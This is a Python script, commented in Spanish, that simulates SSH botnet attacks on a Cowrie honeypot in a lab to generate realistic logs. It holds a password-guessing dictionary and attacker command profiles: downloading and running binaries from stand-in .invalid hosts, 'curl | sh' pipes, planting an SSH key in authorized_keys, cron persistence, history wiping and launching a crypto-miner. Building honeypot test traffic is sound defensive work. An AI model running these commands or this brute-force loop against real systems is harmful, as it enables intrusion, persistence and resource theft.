"""Bot que ataca el honeypot Cowrie en bucle hasta que se detiene el contenedor.

Uso: python atacar.py            (bucle infinito, perfiles al azar)
     python atacar.py <perfil>   (un solo ataque de ese perfil)

Cada ataque elige un perfil (fuerza bruta, reconocimiento, dropper, persistencia,
minero) con variaciones aleatorias, para que no haya dos iguales. Las URL usan el
dominio reservado .invalid, que nunca resuelve: no se descarga nada real.
"""

import random
import signal
import socket
import sys
import time

import paramiko

HOST, PUERTO = "cowrie", 2222
ESPERA_MAX = 60          # segundos esperando a que Cowrie acepte conexiones
PAUSA = (3, 10)          # segundos entre ataques

DICCIONARIO = [
    ("root", "123456"), ("root", "password"), ("root", "root"), ("admin", "admin"),
    ("root", "12345678"), ("root", "toor"), ("admin", "123456"), ("root", "qwerty"),
    ("user", "user"), ("test", "test"), ("root", "1234"), ("oracle", "oracle"),
    ("root", "admin"), ("postgres", "postgres"), ("root", "111111"), ("guest", "guest"),
    ("root", "P@ssw0rd"), ("ftpuser", "ftpuser"), ("root", "changeme"), ("admin", "password"),
    ("ubnt", "ubnt"), ("support", "support"), ("root", "alpine"), ("git", "git"),
    ("deploy", "deploy"), ("root", "raspberry"), ("hadoop", "hadoop"), ("root", "default"),
]
CREDENCIALES = [("root", "admin123"), ("pi", "raspberry"), ("ubuntu", "ubuntu")]
BANNERS = ["SSH-2.0-libssh_0.9.6", "SSH-2.0-Go", "SSH-2.0-PUTTY", "SSH-2.0-paramiko_2.12.0",
           "SSH-2.0-OpenSSH_7.4p1", "SSH-2.0-libssh2_1.10.0"]
SERVIDOR_MALWARE = ["descargas.invalid", "cdn-update.invalid", "45-cdn.invalid"]


def _url(ruta: str) -> str:
    return f"http://{random.choice(SERVIDOR_MALWARE)}/{ruta}"


def fuerza_bruta() -> tuple[int, list[str]]:
    return random.randint(12, 25), random.choice([["id"], ["uname -a"], ["whoami"], []])


def reconocimiento() -> tuple[int, list[str]]:
    opciones = ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "free -m", "whoami", "w",
                "ps aux", "ifconfig", "ip addr", "cat /etc/os-release", "lscpu", "netstat -tulpn"]
    return random.randint(2, 6), random.sample(opciones, random.randint(3, 7))


def dropper() -> tuple[int, list[str]]:
    binario = random.choice([".k", ".x86", "sshd2", ".kworker"])
    bajar = random.choice([f"wget {_url('bins/x86_64')} -O {binario}",
                           f"curl -s -o {binario} {_url('b/x86')}",
                           f"tftp -g -r x86 -l {binario} 10.66.0.250"])
    pasos = ["cd /tmp || cd /var/tmp", bajar, f"chmod +x {binario}", f"./{binario}"]
    if random.random() < 0.5:
        pasos.append(f"curl -s {_url('i.sh')} | sh")
    return random.randint(1, 4), pasos + [f"rm -f {binario}"]


def persistencia() -> tuple[int, list[str]]:
    cada = random.choice(["*/5", "*/10", "0"])
    return random.randint(2, 8), [
        "mkdir -p ~/.ssh",
        'echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDejemploNoEsUnaClaveReal atacante@c2" >> ~/.ssh/authorized_keys',
        "chmod 600 ~/.ssh/authorized_keys",
        f'(crontab -l; echo "{cada} * * * * curl -s {_url("u.sh")} | sh") | crontab -',
        random.choice(["history -c", "rm -f ~/.bash_history", "unset HISTFILE"]),
    ]


def minero() -> tuple[int, list[str]]:
    nombre = random.choice(["xmrig", "minerd"])
    return random.randint(3, 10), [
        random.choice(["nproc", "cat /proc/cpuinfo | grep -c processor"]),
        f"wget {_url(nombre + '.tar.gz')}", f"tar xzf {nombre}.tar.gz",
        f"./{nombre} -o stratum+tcp://pool.invalid:{random.choice([3333, 4444, 5555])} "
        f"-u CARTERA_FICTICIA --background",
    ]


def completo() -> tuple[int, list[str]]:
    """Cadena entera, como las botnets tipo Outlaw: reconocer, instalar, persistir y limpiar."""
    binario = random.choice([".x", ".dbus", ".sshd"])
    return random.randint(5, 12), [
        "uname -a", "cat /proc/cpuinfo | grep -c processor",
        "cd /tmp", f"wget {_url('bins/x86_64')} -O {binario}", f"chmod +x {binario}", f"./{binario}",
        "mkdir -p ~/.ssh",
        'echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDejemploNoEsUnaClaveReal atacante@c2" >> ~/.ssh/authorized_keys',
        f'(crontab -l; echo "*/10 * * * * /tmp/{binario}") | crontab -',
        "history -c",
    ]


PERFILES = {f.__name__: f for f in (fuerza_bruta, reconocimiento, dropper, persistencia, minero, completo)}


def conectar(banner: str) -> paramiko.Transport:
    limite = time.monotonic() + ESPERA_MAX
    while True:
        try:
            sock = socket.create_connection((HOST, PUERTO), timeout=10)
            break
        except OSError:
            if time.monotonic() > limite:
                raise
            time.sleep(2)
    transporte = paramiko.Transport(sock)
    transporte.local_version = banner
    transporte.start_client(timeout=15)
    return transporte


def atacar(nombre: str) -> None:
    n_fallos, comandos = PERFILES[nombre]()
    banner = random.choice(BANNERS)
    transporte = conectar(banner)

    # Todos los intentos en la misma conexión, como hacen muchos bots.
    for usuario, password in random.sample(DICCIONARIO, n_fallos):
        try:
            transporte.auth_password(usuario, password)
        except paramiko.AuthenticationException:
            continue
        except paramiko.SSHException:
            break  # el servidor cortó tras demasiados intentos
    if not transporte.is_active():
        transporte = conectar(banner)
    usuario, password = random.choice(CREDENCIALES)
    transporte.auth_password(usuario, password)

    canal = transporte.open_session()
    canal.get_pty()
    canal.invoke_shell()
    for comando in comandos + ["exit"]:
        canal.send((comando + "\n").encode())
        time.sleep(random.uniform(0.8, 2.0))  # ritmo de bot, y wget tarda en fallar
        while canal.recv_ready():
            canal.recv(65536)
    transporte.close()
    print(f"[{nombre}] {n_fallos} fallos, acceso como {usuario}, {len(comandos)} comandos", flush=True)


def bucle() -> None:
    print("Simulador en marcha: atacando hasta que se detenga el contenedor", flush=True)
    while True:
        nombre = random.choice(list(PERFILES))
        try:
            atacar(nombre)
        except (paramiko.SSHException, OSError) as e:
            print(f"[{nombre}] ataque interrumpido: {e}", flush=True)
        time.sleep(random.uniform(*PAUSA))


if __name__ == "__main__":
    # `docker compose stop` envía SIGTERM: salir limpio en lugar de morir con código 143.
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))
    if len(sys.argv) == 1:
        bucle()
    elif len(sys.argv) == 2 and sys.argv[1] in PERFILES:
        atacar(sys.argv[1])
    else:
        print(f"Uso: python atacar.py [{'|'.join(PERFILES)}]", file=sys.stderr)
        sys.exit(2)
